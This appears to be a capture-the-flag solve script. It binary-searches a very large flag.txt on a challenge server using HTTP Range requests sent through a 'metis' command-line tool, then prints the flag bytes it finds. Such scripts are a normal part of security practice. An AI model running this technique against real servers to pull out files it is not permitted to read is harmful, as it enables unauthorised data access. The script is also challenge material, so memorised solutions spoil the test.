"""Binary-search flag offset in flag.txt via metis web request Range reads."""
import json, subprocess, sys
run, url = sys.argv[1], sys.argv[2]
SIZE = 0x7FFFFFFFFFFFFFFF
def read(start, length):
    out = subprocess.run(['.venv/bin/metis', 'web', 'request', run, url, '--header',
                          f'Range: bytes={start}-{start+length-1}'], capture_output=True, text=True)
    r = json.loads(out.stdout)['responses'][0]
    return r['status'], r.get('body') or ''
lo, hi = 8, SIZE - 1
n = 0
while lo < hi:
    mid = (lo + hi) // 2
    st, b = read(mid, 1); n += 1
    if b == '.':
        lo = mid + 1
    else:
        hi = mid
    if n == 1: print('first', st, repr(b), file=sys.stderr)
st, b = read(lo, 512)
print(hex(lo), n, st, b.rstrip('!'))
